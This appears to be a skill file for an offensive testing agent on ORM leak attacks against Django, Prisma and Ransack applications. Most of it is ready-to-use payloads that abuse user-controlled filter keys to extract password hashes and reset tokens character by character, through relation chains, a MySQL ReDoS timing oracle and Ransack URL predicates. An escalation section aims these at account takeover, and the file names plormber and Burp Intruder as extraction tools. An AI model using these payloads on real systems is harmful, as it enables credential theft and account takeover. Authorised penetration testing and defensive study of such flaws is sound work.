---
name: orm-leak
description: "ORM leak testing (Django/Prisma/Ransack). Use when a filter/search param maps directly to ORM lookup keys (filter[...], __lookups, q[...]), letting you query hidden fields."
metadata:
  user-invocable: "true"
---

# ORM Leak

## Shortcut
When user input controls ORM filter *keys* (not just values), filter on sensitive columns and traverse relations to exfiltrate them. Django: `password__startswith`, relation chains. Prisma: `select`/`include` on `createdBy.password`, or `startsWith` boolean brute force. Ransack (<4.0): `q[..._start]` URL predicates. Extract char-by-char via true/false responses.

## Detection
- Pass a lookup like `password__startswith=a` (Django) / `filter[createdBy][resetToken][startsWith]=0` (Prisma): if results change with the guess, it's leaking.
- False positives: a param that's just a value (not a key) or an allowlisted field set. Confirm you can reach a field that isn't normally returned.

## Payloads
Django (`filter(**request.data)`):
```json
{"username":"admin","password__startswith":"p"}          # self
{"created_by__user__password__contains":"p"}             # one-to-one relation
{"created_by__departments__employees__user__password__startswith":"p"}   # m2m
```
Error-based (MySQL ReDoS oracle — matching regex times out -> 500):
```json
{"created_by__user__password__regex":"^(?=^pbkdf2).*.*.*.*.*.*.*.*!!!!$"}
```
Prisma (`where: req.query.filter`):
```json
{"filter":{"select":{"createdBy":{"select":{"password":true}}}}}
filter[createdBy][resetToken][startsWith]=06
```
Ransack URL predicates:
```
/posts?q[user_reset_password_token_start]=2
/labs?q[creator_roles_name_cont]=superadmin&q[creator_recoveries_key_start]=0
```

## Bypasses
- Field not directly selectable -> reach it through a relation (`created_by__...__password`) or nested `some` filters (Prisma m2m).
- Boolean-only responses -> time-based via regex ReDoS (Django/MySQL) or plormber (Prisma).

## Escalation & Impact
- Exfiltrate password hashes / reset tokens -> account takeover; dump PII across relations.
- Demonstrate by recovering one user's reset token or password-hash prefix.

## Tools
- [plormber](https://github.com/elttam/plormber) (time-based Prisma), Burp Intruder for char-by-char.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/ORM%20Leak
- https://www.elttam.com/blog/plormbing-your-django-orm/
